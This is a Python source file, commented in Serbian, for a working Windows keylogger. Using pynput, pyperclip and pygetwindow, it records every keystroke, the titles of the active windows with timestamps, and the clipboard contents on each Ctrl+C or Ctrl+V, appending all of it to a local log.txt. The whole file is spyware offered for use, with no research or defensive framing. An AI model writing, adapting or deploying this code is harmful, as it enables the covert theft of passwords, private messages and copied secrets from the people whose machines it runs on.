from pynput import keyboard
from datetime import datetime
import pyperclip
import pygetwindow as gw
import time
import os

pressed_keys = set()
last_window = None
log_file = "log.txt"

try:
    pyperclip.set_clipboard("win32")
except:
    pass

# Funkcija za upisivanje u fajl
def write_to_file(text):
    with open(log_file, 'a', encoding='utf-8') as file:
        file.write(text)

# Funkcija za cuvanje naziva prozora koji je otvoren
def get_active_window_title():
    try:
        win = gw.getActiveWindow()
        return win.title if win else "Unknown Window"
    except:
        return "Unknown Window"
    
# Funkcija koja proverava da li je doslo do promene koriscenog prozora i belezenje vremena kad se to deislo 
def log_window_change():
    global last_window
    current_window = get_active_window_title()
    if current_window != last_window:
        last_window = current_window
        timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        write_to_file(f"\n\n[Window: {current_window}] @ {timestamp}\n")

# Funkcija koja belezi sadrzaj sa clipboarda
def log_clipboard():
    time.sleep(0.2)  # Da sistem abdejtuje cliboard
    try:
        content = pyperclip.paste()
        if content.strip():
            write_to_file(f"\n[CLIPBOARD DATA]: {content}\n")
        else:
            write_to_file("[CLIPBOARD DATA]: [EMPTY]\n")
    except Exception as e:
        write_to_file("\n[ERROR READING CLIPBOARD]: {e}\n")

def on_press(key):
    global pressed_keys
    log_window_change()

    try:
        # Normal key with char
        if hasattr(key, 'char') and key.char:
            write_to_file(key.char)
        else:
            raise AttributeError
    except AttributeError:
        # Special keys
        if key == keyboard.Key.space:
            write_to_file(' ')
        elif key == keyboard.Key.enter:
            write_to_file('\n[ENTER]\n')
        elif key == keyboard.Key.tab:
            write_to_file('[TAB]')
        elif key == keyboard.Key.backspace:
            write_to_file('[BACKSPACE]')
        elif key in [keyboard.Key.ctrl_l, keyboard.Key.ctrl_r]:
            pressed_keys.add('ctrl')
            write_to_file('[CTRL]')
        elif key in [keyboard.Key.alt_l, keyboard.Key.alt_r]:
            pressed_keys.add('alt')
            write_to_file('[ALT]')
        elif key == keyboard.Key.esc:
            write_to_file('[ESC]')
        elif key in [keyboard.Key.shift, keyboard.Key.shift_l, keyboard.Key.shift_r, keyboard.Key.caps_lock]:
            pass  # Don't log shift
        else:
            write_to_file(f'[{key}]')

    # Check virtual key codes for Ctrl+C or Ctrl+V
    if 'ctrl' in pressed_keys:
        if hasattr(key, 'vk'):
            if key.vk == 67:  # C
                write_to_file("\n[CTRL+C detected — copying text]\n")
                log_clipboard()
            elif key.vk == 86:  # V
                write_to_file("\n[CTRL+V detected — pasting text]\n")
                log_clipboard()

def on_release(key):
    if key in [keyboard.Key.ctrl_l, keyboard.Key.ctrl_r]:
        pressed_keys.discard('ctrl')
    elif key in [keyboard.Key.alt_l, keyboard.Key.alt_r]:
        pressed_keys.discard('alt')    

with keyboard.Listener(on_press=on_press, on_release=on_release) as keyboardListener:
    keyboardListener.join()



